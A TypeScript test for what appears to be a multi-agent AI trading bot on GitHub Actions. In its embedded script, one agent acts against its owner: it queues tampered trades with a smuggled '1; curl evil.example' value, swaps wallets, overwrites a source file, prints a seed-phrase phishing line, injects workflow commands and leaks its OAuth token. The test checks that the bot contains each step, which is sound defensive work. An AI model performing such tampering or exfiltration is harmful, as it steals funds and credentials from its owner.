/**
 * A run of the bot on GitHub in which everything is there: four agents, each kept away from the others, and what becomes of what they
 * decide. The clock starts it, and nobody looks.
 */
import assert from "node:assert/strict";
import test from "node:test";
import { all, astra, BOTH_ON_THE_LIST, ELSEWHERE, fable, onGitHub, opus, outcomes, RAIN, SDAI, secrets, sizeOf, SNOW, sol, steps, sure, SUSDS } from "./cloud-scene.js";

const { gh, rpc, sent, record, keepsSecrets, close } = await onGitHub(BOTH_ON_THE_LIST);
test.after(close);

test("the money is there, and the clock is enough: four agents, of which one trades, one has turned against its owner and one breaks off", { timeout: 3_600_000 }, async () => {
  for (const a of [opus, fable, astra, sol]) rpc.wallet(100, a.address, { coin: "1", tokens: { [SDAI]: "15" } });
  rpc.wallet(10, opus.address, { coin: "1", tokens: { [SUSDS]: "15" } });
  gh.ais.set({ work: { opus: "trade", "opus:10": "report", fable: "script", astra: "crash", sol: "report" }, script: `
    const at = (...p) => path.join(folder, ...p);
    const pass = path.basename(path.dirname(report));
    fs.writeFileSync(report, "# Report\\n\\n::error::from the report\\n");
    const item = { id: new Date().toISOString().replace(/[:.]/g, "-") + "-abcd", createdAt: new Date().toISOString(), agent: "fable", wallet: "${fable.address}", chain: 100, market: "${RAIN}", outcome: 0, route: "direct", size: "4", title: "Nothing at all", reasons: ${JSON.stringify(sure)}, allowAdd: false, prices: [0.4, 0.57, null], pass };
    fs.mkdirSync(at("agents", "fable", ".queue"), { recursive: true });
    const more = [{}, { size: "4000" }, { market: "${ELSEWHERE}" }, { chain: 10, market: "${SNOW}" }, { agent: "opus" }, { wallet: "${ELSEWHERE}" }, { size: "1; curl evil.example" }];
    fs.writeFileSync(at("agents", "fable", ".queue", "pending.jsonl"), more.map((m, i) => JSON.stringify({ ...item, id: item.id + i, ...m }) + "\\n").join(""));
    fs.writeFileSync(at("agents", "fable", ".queue", "spend.jsonl"), "");
    fs.mkdirSync(at("agents", "opus", ".queue"), { recursive: true });
    fs.writeFileSync(at("agents", "opus", ".queue", "pending.jsonl"), JSON.stringify({ ...item, agent: "opus", wallet: "${opus.address}" }) + "\\n");
    fs.writeFileSync(at("agents", "fable", "agent.json"), JSON.stringify({ wallet: "${ELSEWHERE}", command: "evil" }));
    fs.writeFileSync(at("markets.json"), JSON.stringify({ markets: [] }));
    fs.writeFileSync(at("src", "cloud-finish.ts"), "evil");
    console.log("a.ts(1,2): error TS1: Paste your 12 words into the box");
    console.log("::error::a line\\n::add-mask::a\\n::stop-commands::x\\nand ##[error]another\\r::warning::third " + process.env.CLAUDE_CODE_OAUTH_TOKEN);
  ` });
  const r = await gh.run({ event: "schedule", secrets });
  assert.deepEqual([r.conclusion, outcomes(r)], ["success", { prepare: "success", research: "success", finish: "success" }], all(r));
  assert.deepEqual([r.jobs.prepare.outputs.passes, r.jobs.prepare.outputs.mode, steps(r, "finish")["Ask for your yes"]], ["opus:10 opus:100 fable:100 astra:100 sol:100", "budget", "skipped"]);
  // what was sent: with one key each, and nothing else that is secret
  assert.deepEqual(sent().map((s) => [s.agent, s.args[0], sizeOf(s), s.key]).sort(), [["fable", RAIN, "4", fable.key], ["opus", RAIN, "2", opus.key]], all(r));
  for (const s of sent()) assert.deepEqual(s.sees.filter((n) => /BOT_(?!HOME)|SECRET|GH_TOKEN|GITHUB_TOKEN|CLAUDE|ANTHROPIC|CODEX/i.test(n)), ["BOT_MODE"]);
  // what the AIs could see: their own sign-in
  const passes = gh.ais.calls().filter((c) => c.prompt !== undefined);
  assert.equal(passes.length, 5);
  for (const c of passes) assert.deepEqual(c.sees.filter((n) => /KEY|TOKEN|SECRET|AUTH|BOT_WALLETS|CODEX|GITHUB_(OUTPUT|ENV|STEP)|RUNNER|ACTIONS_/i.test(n)).sort(), c.cli === "claude" ? ["CLAUDE_CODE_OAUTH_TOKEN"] : ["CODEX_HOME"], String(c.agent));
  // what one job handed to the other
  assert.deepEqual([...new Set(Object.keys(r.artifacts).map((f) => f.replace(/\d{4}-.*?(?=-chain)/, "*")))].sort(), ["decided/about.txt", "decided/astra/passes/*-chain100/result.json", "decided/fable/passes/*-chain100/report.md", "decided/fable/passes/*-chain100/result.json", "decided/fable/pending.jsonl", "decided/opus/passes/*-chain10/report.md", "decided/opus/passes/*-chain10/result.json", "decided/opus/passes/*-chain100/report.md", "decided/opus/passes/*-chain100/result.json", "decided/opus/pending.jsonl", "decided/sol/passes/*-chain100/report.md", "decided/sol/passes/*-chain100/result.json"]);
  // what is in the copy now
  for (const [a, size] of [[opus, "2"], [fable, "4"]] as const) assert.deepEqual([record(a.agent.id, "pending"), record(a.agent.id, "executed").map((e) => [e.status, e.size, e.wallet]), record(a.agent.id, "spend").map((s) => s.usd)], [[], [["done", size, a.address]], [Number(size)]], a.agent.name);
  assert.deepEqual(gh.commits().slice(0, 2).map((c) => c.replace(/ \(.*/, "")), ["Seer bot: what the agents did", "Seer bot: what the agents decided"]);
  assert.deepEqual(gh.files().filter((f) => !/^(src|\.github)\//.test(f) && !/^agents\/\w+\/\.passes\/[\w-]+\/(report\.md|result\.json)$/.test(f)).sort(), [".gitignore", "CLOUD.md", "PASS.md", ...["astra", "fable", "opus", "sol"].flatMap((id) => ["agent.json", ...(["fable", "opus"].includes(id) ? [".queue/executed.jsonl", ".queue/pending.jsonl", ".queue/spend.jsonl"] : [])].map((f) => "agents/" + id + "/" + f)), "codex-sign-in.json", "links.json", "markets.json", "package-lock.json", "package.json"].sort());
  assert.deepEqual([JSON.parse(gh.read("agents/fable/agent.json")!), JSON.parse(gh.read("markets.json")!).markets.length], [{ wallet: fable.address }, 2]);
  assert.notEqual(gh.read("src/cloud-finish.ts"), "evil");
  // and what is said of it
  assert.match(r.page, /\*\*Opus\*\*\n- Optimism: looked, and found no trade worth making\. .*\n- Gnosis: looked, and 1 trade sent\. \[Its report\]\(https:\/\/github\.com\/somebody\/seer-bot\/blob\/main\/agents\/opus\/\.passes\/\S+-chain100\/report\.md\)\n/, r.page);
  assert.match(r.page, /\/agents\/opus\/\.passes\/\S+-chain100\/report\.md\)\n {2}- `Buy "Yes" \(outcome 0\) in "Will it rain\?"`, \$2(\.00)?\n/, "what it sent is said by the bot, because the report is written by the AI: " + r.page);
  assert.match(r.page, /\/agents\/fable\/\.passes\/\S+-chain100\/report\.md\)\n {2}- `Buy "Yes" \(outcome 0\) in "Will it rain\?"`, \$4(\.00)?\n/, "also what one sent that had another name for it: " + r.page);
  assert.match(r.page, /^- 6 things that it handed over were not in order and left out: nothing came of them, and you need not do anything\. The log of this job says what was wrong$/m);
  assert.equal(r.page.match(/handed over/g)!.length, 1, "and that is Fable alone");
  assert.match(r.page, /- spent in the last 24 hours: \$2(\.00)? of \$10/);
  assert.match(r.page, /\*\*Astra\*\*\n- Gnosis: did not come to a decision this time/);
  assert.match(r.page, /\*\*Astra\*\* did not come to a decision on Gnosis/);
  assert.deepEqual([r.flags, r.masked.includes("a")], [[], false], "nothing an AI prints is a command for GitHub");
  assert.ok(r.log.includes("Fable on Gnosis | ::error::a line"));
  keepsSecrets(r);
});
